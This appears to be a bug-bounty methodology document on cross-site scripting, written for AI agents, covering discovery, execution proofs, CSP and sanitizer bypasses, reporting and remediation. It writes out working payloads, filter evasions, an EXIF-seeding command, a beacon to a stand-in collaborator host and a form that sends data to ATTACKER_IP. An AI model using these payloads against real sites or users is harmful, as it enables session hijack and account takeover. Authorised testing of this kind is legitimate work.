---
class: xss
kind: bug-bounty-methodology
audience: ai-agent
version: 1.1
last-refresh: "2026-12-15"
source: "authored to vault conventions; facts verified against upstream sources 2026-12-02; supplement 1 2026-12-15: CSP-bypass deltas (policy injection, unsafe-eval, upload-to-allowed-origin), upload/EXIF carriers, filter-evasion families, tooling flags — rewritten from aw-junaid/bug-bounty methodology (MIT; accessed 2026-12-15; facts verified against primary advisories), additions-only"
provenance: "upstream facts: PortSwigger Web Security Academy (cross-site scripting: reflected, stored, DOM-based; DOM-based vulnerabilities source/sink lists; content security policy; accessed 2026-12-02), OWASP Cross Site Scripting Prevention Cheat Sheet and DOM-based XSS Prevention Cheat Sheet (accessed 2026-12-02), MDN (Element.innerHTML, Content-Security-Policy script-src / require-trusted-types-for / trusted-types, Trusted Types API, Set-Cookie HttpOnly; accessed 2026-12-02), W3C CSP3 and Trusted Types specifications (accessed 2026-12-02), React (react.dev dangerouslySetInnerHTML), Angular (angular.dev security), Vue (vuejs.org template syntax v-html), Cure53 DOMPurify README, Heiderich et al. mXSS research (Cure53, 2013), hahwul/dalfox README (accessed 2026-12-02); corpus: 40 writeup files (marker-gated; internal coverage ledger); supplement 1 2026-12-15: aw-junaid/bug-bounty xss.md, csp.md, xss-cheatsheet.md, csp.md cheatsheet (MIT; accessed 2026-12-15) — deltas verified against n8n GHSA-2p9h-rqjw-gm92 (CVE-2026-27578), the PortSwigger WSA CSP page (policy injection via script-src-elem), and the dalfox CLI reference (-b/--blind, --blind-oob); additions-only"
---

# Cross-Site Scripting (XSS) Methodology

Companion overview: [[xss]]. Tools are named in prose; the tools vault
owns their reference pages. Ecosystem-specific detail (per-framework
template internals, the AngularJS expression-sandbox history, a specific
product's sink CVEs) is named here and continues in the relevant unit of
the technology vault — this methodology owns the class-generic path.

Scope discipline runs through every phase. XSS proof means **cross-user
code execution**, and the delivery step points a payload at a real
person's browser — so keep proofs benign and self-targeted:
`alert(document.domain)` or a console log into your own test session,
never a weaponized payload fired at an uninvolved user, an admin, or a
support agent outside what the program authorized. Blind-XSS payloads
that call home are low-volume and carry only a non-sensitive beacon.
State-changing actions driven through an XSS (account changes, posting
as the victim) are demonstrated against your own test accounts and gated
on explicit agreement. One request, one canary, your own session: that
is enough to establish the class.

## 1. The XSS model in one page

Caller-controlled data reaches a context the browser interprets as code
— HTML markup, a JavaScript program, a URL scheme, or CSS — and executes
in the vulnerable page's origin. An echoed value or rendered markup is
not the finding; the finding is **execution in the origin**, and what
that execution reaches (another user's session, an admin action, a
stored payload that spreads) is a separate claim to evidence. Work the
chain in order: find the entry, identify the context, confirm execution,
map what the position reaches, defeat the filter / sanitizer / CSP,
report the execution.

### Where the money is (triage priority)

| Priority | Position | Establishes | Does not establish |
|---|---|---|---|
| 1 | Stored XSS rendered for other users | Cross-user execution at scale; self-propagation if the sink is on shared content | Admin compromise unless an admin view is evidenced |
| 2 | Blind XSS firing in a privileged console | Execution in a higher-privilege principal's session | Which actions ran — capture what the callback proves |
| 3 | Reflected XSS in an authenticated area with a working delivery | Actions as the victim once they follow the link | Impact beyond the victim's own privilege |
| 4 | DOM XSS from a server-invisible source (URL fragment, postMessage) | Execution that bypasses server logging and WAFs | That the server is involved at all — it may not be |
| 5 | Reflected XSS, unauthenticated, no sensitive actions | Origin execution | Material impact until a target action or data is shown |

Severity tracks **whose session executes it and what that principal can
do**, not the alert box. A reflected `alert` on a login page is a lower
finding than a stored one-pixel beacon that runs in the admin console.

### Triage intake — four answers that set the plan

1. **Type × delivery.** Reflected (per-victim link / cross-site POST),
   stored (plant once, renders for others), or DOM (client-side flow,
   maybe server-invisible)? And who can be made to execute it — only
   yourself (self-XSS, not yet a finding), any authenticated user, or a
   higher-privilege principal (blind)?
2. **Execution context.** Which slot does the value land in — HTML
   element content, HTML attribute (quoted or unquoted), a JavaScript
   string/context, a URL/`href`, or CSS? This decides the breakout, and
   it is the first thing to establish after you see the reflection.
3. **Defenses in the path.** Output encoding (for which context?), a
   sanitizer (which one, run where?), CSP (what directives — is there a
   nonce, `'strict-dynamic'`, `'unsafe-inline'`?), framework
   auto-escaping, Trusted Types? Each defense has its own bypass class
   (Phase 3).
4. **What is already confirmed.** Reflection without encoding / a canary
   that executed / a source→sink flow read in the client JavaScript / a
   blind callback received — sets the starting phase.

## Phase 0 — Find the entry and the sink

### 0.1 Reflected reflection discovery

Inject a unique, greppable, non-triggering marker (letters and digits
only — `xss7f3k9d`) into every parameter, every path segment, and the
headers that get rendered (`Referer`, `User-Agent`, `X-Forwarded-For`,
custom app headers). Then find the marker in the response and record
**how it came back** — which of these survived untransformed:

    < > " ' ` / = ( ) { } ;  and whitespace

Parameter and field lexicon to prioritise in an input inventory:

    q query search term keyword name title comment message body
    description bio nickname redirect return returnUrl next url
    callback ref referrer lang locale tab view page id filename

A marker that comes back with `<` and `>` intact is already most of the
way to an HTML-context finding; one where only the quote characters
survive points at an attribute or JavaScript-string context. Reflection
in *multiple* places from one input is common — check every occurrence,
their contexts differ.

### 0.2 DOM source → sink discovery

DOM XSS is found by reading JavaScript, not by diffing responses. Pull
the page's scripts (and source maps where present) and trace flows from
a **source** to a **sink**:

- **Sources** (attacker-controllable reads): `location` and its parts
  (`location.search`, `location.hash`, and the wider
  `window.location`), `document.URL`, `document.documentURI`,
  `document.baseURI`, `document.referrer`, `document.cookie`,
  `window.name`, `history.pushState`/`replaceState` state,
  `localStorage` / `sessionStorage`, `IndexedDB`, and `postMessage`
  event data.
- **HTML-writing sinks** (value parsed as markup): `document.write`,
  `document.writeln`, `element.innerHTML`, `element.outerHTML`,
  `element.insertAdjacentHTML`, assigning an `on*` event-handler
  property, and the jQuery sinks `html()`, `append()`, `before()`,
  `after()`, `wrap()`, `jQuery.parseHTML()` / `$.parseHTML()`, and the
  `$()` selector when fed a markup string.
- **Code-executing sinks** (value interpreted as JavaScript, per the
  OWASP DOM cheat sheet and the browser Trusted Types taxonomy):
  `eval`, the `Function` constructor, and string arguments to
  `setTimeout` / `setInterval`.

The URL is the most common source; the `#` fragment is the highest-value
one because it is never sent to the server, so a fragment→sink flow is
invisible server-side. A `postMessage` handler that trusts
`event.data` without checking `event.origin` and writes it to a sink is
a cross-origin DOM-XSS entry.

### 0.3 Stored injection points

Map every **write-here / render-there** pair: a field you can set and a
place — possibly a different page, possibly viewed by a different
principal — where it is rendered. Comments, display names, reviews,
support-ticket bodies, filenames shown in listings. Record the two
operations separately (who can write; who renders it, and with what
privilege), the same way a delayed command-injection path is recorded —
a low-privilege writer and an admin renderer are two different
principals.

### 0.4 Blind surfaces

Seed out-of-band payloads (Phase 1.4) into fields whose render point you
cannot see: `User-Agent` and `Referer` (land in admin analytics and log
viewers), contact / company / address fields (land in back-office CRM
views), uploaded file names and document metadata (land in an
asset-review console). These fire later, in someone else's browser.

### 0.5 First 15 minutes checklist

- Inject the greppable marker into every parameter, path, and rendered
  header in one pass; record the surviving character set per reflection.
- Pull client JavaScript; list source→sink flows, flagging fragment and
  `postMessage` entries.
- Map stored write/render pairs and note the rendering principal.
- Seed blind beacons into `User-Agent`, `Referer`, and back-office
  fields.
- Fingerprint the framework (React/Angular/Vue) and look for the
  escape-hatch calls; fingerprint the product for known sink CVEs.

## Phase 1 — Confirm the context, then confirm execution

### 1.1 Identify the context before choosing a payload

From the surviving-character record in 0.1, classify the slot — this
decides the breakout and prevents wasted payloads:

| What surrounds your marker | Context | What you need to break out |
|---|---|---|
| Between tags: `<p>xss7f3k9d</p>` | HTML element content | Introduce a tag; `<` and `>` must survive |
| In a quoted attribute: `value="xss7f3k9d"` | Quoted HTML attribute | Close the quote and the tag, or add an event-handler attribute |
| In an unquoted attribute: `value=xss7f3k9d` | Unquoted HTML attribute | Whitespace ends the value — add an `on*=` handler with no quote break needed |
| Inside a script string: `var x = 'xss7f3k9d'` | JavaScript string | Close the string / statement, or stay in-string if the sink is `eval`-like |
| In a URL slot: `href="xss7f3k9d"` | URL / `href` | A `javascript:` (or `data:`) scheme — no angle brackets required |
| In a `style` value | CSS | Structural break or a URL-loading property — narrow, often inert |

### 1.2 Minimal execution proof

Prove execution with a benign, origin-revealing payload — not a bare
script tag, which will not run through several of the common sinks:

- **HTML context:** `<img src=1 onerror=alert(document.domain)>` — an
  element that loads a resource and runs its error handler. Through
  `innerHTML` an injected `<script>` does **not** execute and an
  `svg onload` does **not** fire, so `img`/`iframe` with
  `onerror`/`onload` is the reliable DOM-sink primitive.
- **Attribute context:** break out (`"><img src=1 onerror=...>`), or
  if the tag carries event handlers, inject `" autofocus onfocus=... `.
- **JavaScript-string context:** close the string and statement
  (`';alert(document.domain)//`), or feed an `eval`-class sink directly.
- **URL/`href` context:** `javascript:alert(document.domain)` — verify
  the scheme is not stripped and that a click (or auto-navigation)
  reaches it.

`alert(document.domain)` is preferred over `alert(1)` because the box
shows *which origin executed* — proof that it ran in the target's
origin, not in a sandboxed frame or an attacker page. Where dialog
functions are suppressed (sandboxed iframes block `alert`), use a
visible, benign DOM mutation or a console write as the proof instead.

### 1.3 Out-of-band confirmation (the blind path)

When the exit point is not visible — blind stored XSS, or a context you
cannot observe — the payload must report its own execution. Register an
out-of-band / blind-XSS callback endpoint (a collaborator-style service
or your own logging server) and have the payload beacon to it on
execution, carrying a small non-sensitive label (the rendering URL,
`document.domain`) so the callback locates where it fired:

    "><script>new Image().src='//COLLABORATOR-DOMAIN/b?'+encodeURIComponent(location.host)</script>

Interpret the callback log:

| Observed | Establishes | Does not establish |
|---|---|---|
| Callback carrying the rendering page's origin / DOM detail | Script executed in that origin, in a session you could not see | Which principal, or what actions are possible, until the label says so |
| HTTP callback only, no execution detail (e.g. a prefetch of your URL) | Your markup was fetched or previewed somewhere | That script ran — a link preview or scanner can fetch without executing |
| No callback in the test window | Nothing observed: sink encodes, CSP blocks, surface is dead, or it renders somewhere your beacon can't egress | That the surface is safe — absence is not a clean bill |

Distinguish real execution from a server-side fetch: a security scanner,
link unfurler, or crawler can request your beacon URL without ever
running the script. Require an execution-only signal (a value only
in-page JavaScript could compute — `document.cookie` length,
`document.domain`, a DOM node's text) before calling it XSS rather than
a fetch.

### 1.4 Claim ledger — evidence discipline

Record per claim: the exact entry (request, parameter/field/header, or
source→sink location), the execution context, the proof observed, the
principal whose browser executed it, and the alternative explanations
ruled out. Use explicit states — observed, inferred, not observed, not
assessed. Two discipline points that recur:

- **An echo is not execution.** A reflected marker establishes
  reflection and the surviving character set; it does not establish that
  a browser parsed it as code until a payload executes.
- **Self-XSS is not a finding.** A payload that only you can place into
  your own session needs a demonstrated cross-user delivery (a link
  another user would follow, a stored field another user renders, a
  CSRF-able injection) before it is cross-site scripting rather than a
  console-paste curiosity.

## Phase 2 — Map the capability (what execution buys)

Establish the reach before writing impact; the position is bounded by
the origin's authority and the victim's privilege, not by the payload.

### 2.1 Reach of the origin

Script running in the page's origin can, against your own test session
to prove it and stopping at proof:

- **Read the DOM and same-origin state** — CSRF tokens, anti-automation
  nonces, page content, and any non-`HttpOnly` cookie via
  `document.cookie`.
- **Act as the user through same-origin requests** — issue `fetch`/XHR
  to the application's own endpoints with the victim's ambient cookies
  attached. This works **even when the session cookie is `HttpOnly`**:
  the script cannot read the cookie, but the browser still sends it, so
  state-changing actions (change email, add an API key, post content)
  run as the victim. Demonstrate against your own account.
- **Escalate to account takeover** — read a CSRF token from the DOM,
  then drive the account's own "change email / reset credential /
  create token" endpoint; capture the before/after on your test account.
- **Propagate (stored sinks)** — a payload on shared content that, when
  it executes, re-posts itself spreads user-to-user; note the
  self-propagation property in the report rather than exercising it
  against real users.

### 2.2 Reach by type

- **Stored** reaches every renderer of the affected resource, including
  higher-privilege principals (the blind case) — the widest reach.
- **Reflected** reaches whoever follows the crafted request; impact is
  bounded by your delivery and the victim's privilege.
- **DOM** reaches whoever loads the page with the crafted source
  (fragment, `postMessage` sender); a fragment-sourced flow executes
  without the server seeing the payload, which also means server-side
  defenses never engaged.

### 2.3 Cookie and token capture — gate honestly

Reaching a cookie is not stealing a session: establish whether the
cookie is `HttpOnly` (unreadable by script), whether it is the session
cookie or a non-sensitive one, and whether an exfiltration channel
actually exists under the page's CSP. Report the capability you
evidenced — "non-`HttpOnly` cookie readable and exfiltrable" or
"`HttpOnly` session, not readable, but authenticated actions driven
same-origin" — not a generic "cookie theft".

## Phase 3 — Bypass classes

A reflected marker that comes back encoded, a sanitizer in the path, or
a CSP header is not a safe sink — it is a filter to characterise. Each
defense is defeated by a disagreement between the layer that validated
and the layer (the browser parser) that ultimately executes.

### 3.1 Filter / encoding evasion

| Defense | The disagreement to exploit | Shape (placeholders) |
|---|---|---|
| Blocks `<script>` | Other elements carry event handlers; `innerHTML` won't run `<script>` anyway | `<img src=1 onerror=alert(document.domain)>`, `<svg><animate onbegin=...>` |
| Strips angle brackets but you are in an attribute | No `<`/`>` needed — add a handler or break the quote | `" onmouseover=alert(document.domain) x="` |
| Strips/encodes quotes but you are in an unquoted attribute | Whitespace ends the value; no quote needed | `x onfocus=alert(document.domain) autofocus` |
| Encodes on output for HTML body only | The value lands in a JS string / `href` / attribute where HTML entities don't neutralise it | `javascript:alert(document.domain)` in an `href` |
| Case / keyword blacklist | HTML and JS are case-insensitive for tag/attr names; events and schemes vary | `<iMg OnErRoR=...>`, `java\tscript:` (tab in scheme) |
| Single decode of encoded input | A later component decodes again — double-encode to survive the first pass | `%253Cimg...` where one hop decodes to `%3Cimg...` |
| Server reflects raw but sanitizes on store (or vice-versa) | Reflected and stored paths run different filters | Test both paths independently |

Order of attack: identify context → try the context-native breakout →
vary case/encoding → switch to an event-handler element → switch scheme
(`javascript:`/`data:`). Each failed family narrows the filter's
implementation; record which died — that map is the filter signature and
tells you which primitive survives.

### 3.2 CSP bypass

Read the `Content-Security-Policy` header first; the policy text tells
you which bypass class applies:

| Policy weakness | Why it falls | Technique |
|---|---|---|
| `'unsafe-inline'` in `script-src` | Inline script is permitted outright | Inject an inline `<script>` or handler directly — CSP adds nothing |
| Host allowlist with a JSONP endpoint on an allowed origin | The endpoint reflects a callback name into executable script from an allowed host | Point at the allowlisted JSONP URL with your function name |
| Host allowlist including an open-redirect on an allowed origin | `'self'`/host rules follow to the redirect target | Chain the allowed redirector to attacker script |
| Allowlisted CDN serving a framework gadget (e.g. AngularJS) | Framework expression evaluation runs script with no inline `<script>` | Inject the framework's attribute gadgets referencing the allowlisted library |
| `base-uri` unset | An injected `<base>` repoints relative script URLs | `<base href>` hijack to load script from your origin |
| `object-src` unset | Plugin/embedding elements can execute | `<object>`/`<embed>` vectors |
| Strict policy, egress-only concern | Nonce or enclosed content exfiltrated without script execution | Dangling-markup / anchor-`href` exfiltration of a nonce or token |

The strong policy that resists this set is a per-response
`'nonce-...'` with `'strict-dynamic'` (host allowlist and
`'unsafe-inline'` become ignored) plus `object-src 'none'` and
`base-uri 'none'`; when you see that shape, the host-allowlist and
`base`/`object` classes are closed and only a nonce-reuse or
dangling-markup angle remains. A policy in `Content-Security-Policy-
Report-Only` enforces nothing — it only reports.

### 3.3 Sanitizer and mutation-XSS (mXSS) bypass

When an HTML sanitizer sits in the path (a markdown/rich-text pipeline),
the target is the **parser disagreement** between what the sanitizer
inspected and the DOM the browser finally builds:

- **Mutation XSS** — the browser re-serializes and re-parses markup
  while building the DOM, so a string the sanitizer approved mutates
  into something executable. Namespace-confusion vectors (content that
  switches from HTML to MathML/SVG parsing context on the round-trip)
  are the classic shape. mXSS is why a sanitizer version matters: it is
  an arms race of known parser-differential bypasses, so fingerprint the
  sanitizer and check its advisory history rather than assuming current.
- **Configuration gaps** — a sanitizer loosened with options such as
  allowing unknown URL protocols, or added tags/attributes, reopens the
  class even when its core engine is current. If the application post-
  processes the sanitized output (concatenates, re-parses, hands it to
  another library), the sanitization can be voided after the fact —
  sanitized markup must go straight into a safe sink unchanged.
- **Trusted Types in the way** — if a sink throws a `TypeError` on your
  string, `require-trusted-types-for 'script'` is enforced; the bypass
  is a lax or injectable policy (an over-permissive `default` policy, or
  a named policy you can reach), not a raw string into the sink.

### 3.4 WAF / layer-7 filters

Signature filters in front of the app fall to the same encoding and
parser-disagreement moves: case variation, HTML-entity and URL
encoding, splitting keywords across attributes, and valid-but-unusual
tag/event combinations the signature list did not enumerate. Record
which encodings passed the WAF but still parsed in the browser — the
gap between the two parsers is the finding.

## Phase 4 — Report

### 4.1 Impact framing

State impact as a chain, not a severity label:

    caller prerequisites → injection point & context → violated boundary
      (execution in origin) → principal whose session executed →
      demonstrated consequence → unverified dependencies

The alert box is proof of execution, not the impact — tie the execution
to what the principal's session can do. "Reflected value executes
script" undersells "a crafted link executes script in an authenticated
user's session and drives the account's change-email endpoint, enabling
account takeover". Keep demonstrated consequences separate from
plausible ones: if you proved execution but not the takeover, say so.

Illustrative chains (format, not a scoring table):

- unauthenticated caller → reflected parameter in HTML body, no CSP →
  crafted link executes in a victim's authenticated session → account
  action driven same-origin → high; account takeover if the credential-
  change endpoint is reachable (dependency, state what you proved)
- any user → stored comment rendered to all viewers → executes in an
  admin's console (blind callback received) → admin-session actions
  reachable → critical if the callback evidenced admin context
- user with a crafted fragment → DOM sink from `location.hash`, server
  never sees it → executes client-side → impact bounded by the victim's
  privilege; note that server-side logging/WAF did not engage

### 4.2 Evidence to capture

So a triager reproduces it without guessing:

- The exact entry: full request / crafted URL / stored field, and the
  precise reflection or source→sink location.
- The execution context and the breakout used.
- The benign proof that ran (`document.domain` in the dialog, or the
  blind callback with its origin label) — and the fact that it executed
  in the *target* origin, not a sandbox or an attacker page.
- The principal whose browser executed it, and the delivery path that
  reaches a real user (defeating a self-XSS objection explicitly).
- For stored/blind: the write operation, the render operation, and the
  rendering principal, recorded separately.
- A short screen capture for timing-dependent or blind cases.

### 4.3 Remediation (report-grade) — code pairs

**Context-aware output encoding is the base control**, and it must match
the context the value lands in — HTML-entity encoding for element
content, attribute encoding inside quoted attributes, JavaScript string
encoding inside scripts, URL encoding plus a scheme allowlist for
`href`/`src`, and no interpolation of untrusted data into CSS. Encoding
for the wrong context is the root cause, not a mitigation.

```javascript
// VULNERABLE — value parsed as HTML in a DOM sink
el.innerHTML = location.hash.slice(1);        // fragment → innerHTML
el.innerHTML = '<span>' + userName + '</span>';
```

```javascript
// SECURE — write as text, never as markup
el.textContent = decodeURIComponent(location.hash.slice(1));
// or build nodes explicitly; textContent cannot introduce elements
```

```jsx
// VULNERABLE (React) — escape hatch fed untrusted HTML
<div dangerouslySetInnerHTML={{ __html: comment }} />
```

```jsx
// SECURE (React) — default JSX escaping; render as text
<div>{comment}</div>
// If HTML is genuinely required, sanitize first (see below) and keep
// the output unchanged on its way into the sink.
```

Framework notes for the remediation section: Angular sanitizes
`[innerHTML]` by default and the fix is to **not** reach for
`DomSanitizer.bypassSecurityTrust*`; Vue's `{{ }}` is safe and `v-html`
should never carry user content; React escapes JSX and the fix is to
avoid `dangerouslySetInnerHTML` on untrusted data. When HTML output is a
real requirement, sanitize with a maintained, current sanitizer:

```javascript
// SECURE — sanitize untrusted HTML, then write via a safe sink unchanged
import DOMPurify from 'dompurify';
el.innerHTML = DOMPurify.sanitize(dirtyHtml);   // default config
// Do NOT then re-parse, concatenate, or pass the result through another
// library — post-processing can void the sanitization (mXSS). Keep
// loosening options (unknown protocols, added tags/attrs) off.
```

**Defense in depth, not a substitute for encoding:**

- A **strict CSP** — a per-response `'nonce-...'` with
  `'strict-dynamic'`, plus `object-src 'none'` and `base-uri 'none'` —
  contains an XSS that slips through, and closes the host-allowlist and
  `<base>`/`<object>` bypass classes. Avoid `'unsafe-inline'`.
- **Trusted Types** (`require-trusted-types-for 'script'` with a
  minimal `trusted-types` policy allowlist) make the dangerous DOM sinks
  refuse plain strings, turning a whole family of DOM-XSS sinks into
  enforced typed-value boundaries — now a cross-browser baseline.
- **`HttpOnly`** on session cookies removes script-readable cookie
  theft (not the authenticated-action reach), and `SameSite` limits
  cross-site delivery of reflected vectors.

Fix acceptance: the value is encoded for the context it actually lands
in (or rendered as text); no escape hatch carries untrusted data; the
sanitizer (if any) is current and its output is used unchanged; CSP and
Trusted Types are enforced (not `Report-Only`); and both the reflected
and stored paths that reach the sink are covered, not just the one the
report used.

## Appendix — tool mapping (tools vault owns the pages)

- **dalfox** — open-source XSS scanner (current releases are a Rust
  rewrite; the `scan` subcommand auto-detects URL, file, stdin/pipe,
  raw-request, or HAR input and covers reflected, stored ("SXSS"), and
  DOM-based detection with parameter mining and basic-analysis testing).
  Treat its output as leads to confirm by hand — an automated
  classification is not an execution proof or an impact claim.
- **Burp Suite** — Repeater for manual context work and breakout
  iteration; Intruder for bounded payload variation at a marked
  position; the DOM Invader browser tooling for tracing client-side
  source→sink flows; Collaborator for blind/out-of-band confirmation.
- **Blind-XSS callback services** (XSS-Hunter-style hosted beacons, or
  your own logging endpoint) — register a payload that reports its own
  execution with an origin label for surfaces whose render point you
  cannot see.
- **Browser DevTools** — the primary DOM-XSS instrument: set breakpoints
  on sinks, inspect the live DOM the browser actually built (not the
  response string), and read the enforced CSP and any Trusted Types
  violations from the console.
- **DOMPurify** — on the defensive side, the maintained HTML sanitizer a
  remediation should name; on the offensive side, its advisory history
  is the mXSS-bypass lineage to check against the target's version.

## References

- PortSwigger Web Security Academy: Cross-site scripting (overview),
  Reflected XSS, Stored XSS, DOM-based XSS, DOM-based vulnerabilities
  (source/sink lists), Content Security Policy, AngularJS CSP bypass
  research — portswigger.net, accessed 2026-12-02.
- PortSwigger Burp documentation: testing for blind XSS — accessed
  2026-12-02.
- OWASP Cross Site Scripting Prevention Cheat Sheet and DOM-based XSS
  Prevention Cheat Sheet — cheatsheetseries.owasp.org, accessed
  2026-12-02.
- MDN: Element.innerHTML, Content-Security-Policy/script-src,
  Content-Security-Policy/require-trusted-types-for,
  Content-Security-Policy/trusted-types, Trusted Types API,
  Set-Cookie (HttpOnly) — developer.mozilla.org, accessed 2026-12-02.
- W3C: Content Security Policy Level 3, Trusted Types specification —
  w3.org, accessed 2026-12-02.
- React (react.dev): dangerouslySetInnerHTML / common component
  reference; React 16.9 `javascript:`-URL warning note — accessed
  2026-12-02.
- Angular (angular.dev): Security — sanitization, `[innerHTML]`,
  DomSanitizer bypass APIs; AngularJS 1.x security guide
  (expression-sandbox removal in 1.6) — accessed 2026-12-02.
- Vue (vuejs.org): Template Syntax — text interpolation and `v-html` —
  accessed 2026-12-02.
- Cure53 DOMPurify README (configuration, safe-sink and mXSS guidance);
  Heiderich et al., "mXSS Attacks" (Cure53, 2013) — accessed
  2026-12-02.
- hahwul/dalfox README (subcommands, input auto-detection, detection
  modes) — github.com, accessed 2026-12-02.

## Supplement (2026-12-15) — CSP bypass deltas, upload carriers, filter-evasion families

Source: aw-junaid/bug-bounty methodology and cheatsheet files (XSS and
CSP), rewritten, additions-only. The bulk of the source duplicates the
phases above — context tables, blind seeding, reach mapping,
Report-Only handling, the JSONP / open-redirect / `base-uri` /
`object-src` / CDN-gadget CSP rows, and the strict nonce-policy shape —
so this section carries only what survived a claim-by-claim diff. CSP
facts are verified against the PortSwigger WSA CSP page (the policy-
injection delta was left unmapped by the original ingest even though
that page is cited) and n8n GHSA-2p9h-rqjw-gm92; tool flags against the
dalfox CLI reference.

1. **Locator probe.** `'';!--"<XSS>=&{()}` submitted into a parameter
   exercises every breakout class at once — quote handling, comment
   syntax, tag injection, entity parsing. View-source for `<XSS>` and
   read which surrounding characters survived. It complements 0.1's
   benign alphanumeric marker: run the marker first (it characterises
   the filter without tripping it), the locator second.

2. **EXIF-metadata seeding.** `exiftool -Artist='"><img src=1
   onerror=alert(document.domain)>' image.jpg` — same for
   `-Copyright`, `-Comment`, `-ImageDescription` — plants the payload
   in metadata fields that gallery, profile, and asset-review views
   render. The image itself passes content validation, so this reaches
   render paths that filename and body checks never see; treat it as a
   stored/blind carrier under 0.3's write/render discipline.

3. **SVG and magic-byte polyglot uploads.** A script-bearing SVG
   (`<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)
   </script></svg>`, or an `onload` attribute) executes when the file
   is opened directly or embedded via `<object>`/`<embed>`/`<iframe>`,
   so a same-origin `image/svg+xml` upload link is origin-executing
   XSS. It does **not** execute through `<img src>` — scripting is
   disabled in the image context. GIF89a-prefixed script polyglots
   (`GIF89a/*<svg/onload=alert(1)>*/=alert(1)//;`) defeat magic-byte
   and extension validators, but execute only where the bytes are
   later served into a script-executable context — verify the served
   content type and the embedding element before claiming execution.

4. **CSP rows missing from 3.2.** Four policy shapes the table does not
   carry. `'unsafe-eval'` in `script-src` re-opens `eval`, the
   `Function` constructor, and string-argument `setTimeout`, so
   `eval(atob('...'))` bodies and `<svg><animate
   onbegin=eval(...)>`-style vectors run. Scheme wildcards in
   `script-src` (`https:`, `data:`) admit any origin of that scheme —
   `<script src="data:text/javascript,PAYLOAD">` against a `data:`
   allow. A policy delivered only through an HTML `<meta>` tag
   (http-equiv CSP) still enforces, so check both delivery
   paths before calling a header-absent page unprotected. A missing
   `form-action` lets an injected `<form
   action="https://ATTACKER_IP/">` carry any POSTed data off-origin
   with no script at all — pair it with the dangling-markup class.

5. **Upload-to-allowed-origin script placement.** `script-src 'self'`
   (or any allowlisted host) plus a file upload on that origin makes
   the uploaded file an allowed script source: `<script
   src="/uploads/marker.png">`. The extension is irrelevant — script
   execution follows the served bytes and type, not the filename.
   Audit every allowlisted origin for an upload, a JSONP reflector
   (parameter names `callback`, `jsonp`, `cb`, `function`), or a
   served library gadget (AngularJS `ng-csp` expressions, the
   Prototype.js `Template` class): one writable endpoint on one
   allowed host voids the policy.

6. **Policy injection (header reflection).** Where the response's CSP
   embeds a reflected parameter — classically in `report-uri`, usually
   the final directive — inject a semicolon plus your own directives.
   `script-src` itself cannot be overwritten, but Chromium's
   `script-src-elem` directive governs `<script>` elements separately
   and does override it: an injected `; script-src-elem
   'unsafe-inline'` re-enables element scripts while the original
   `script-src` stands. (Grounded in PortSwigger's WSA page and its
   policy-injection research.)

7. **Content-type-denylist sandbox failure (n8n, CVE-2026-27578).** An
   authenticated workflow author set a webhook response's content type
   to `image/svg+xml` — absent from the denylist of types the
   product's CSP sandbox applied to — and the SVG's script ran in the
   product origin, enabling session hijack and account takeover.
   Fixed in 2.10.1 / 2.9.3 / 1.123.22 (GHSA-2p9h-rqjw-gm92). The
   class generalises: any mitigation that denylists content types
   loses to browser MIME handling and sniffing quirks; allowlists are
   the only stable form. Test every content type the endpoint will
   actually emit, not just the one it advertises.

8. **Parenthesis-free and encoded-call evasions.** Filters that strip
   `()` fall to tagged-template invocation (``alert`1```) and to
   `onerror=alert;throw 1` (the throw routes to the handler). Rebuild
   banned identifiers at runtime with `eval(atob('...'))` or JS string
   escapes (`\u0061lert`, `\x61lert`); in `href` slots the scheme
   itself tolerates entity-encoded whitespace (`jav&#x09;ascript:`).
   `<details open ontoggle=...>` auto-fires without interaction,
   joining `autofocus`/`onfocus` in the no-click event set.

9. **Parameter-mining pipeline.** Harvest historical URLs and their
   parameters from web archives (waybackurls-class tools), mark which
   parameters reflect and which characters survive (Gxss/kxss-class),
   and discover unlinked parameters (Arjun/ParamSpider-class) before
   piping the marked URLs to dalfox. Its CLI reference documents
   `-b https://CALLBACK.example` — seeds a blind-XSS callback URL into
   the scan — and `--blind-oob`, an interactsh-managed session whose
   callbacks return as findings rather than requiring your own
   listener.

10. **Policy triage and callback tooling.** Google's CSP Evaluator
    (csp-evaluator.withgoogle.com) mechanically flags the weak shapes
    in 3.2 and items 4-6 from a pasted policy. A self-hosted
    blind-XSS platform (ezXSS) is the standing alternative to hosted
    beacons when callback data must stay private.
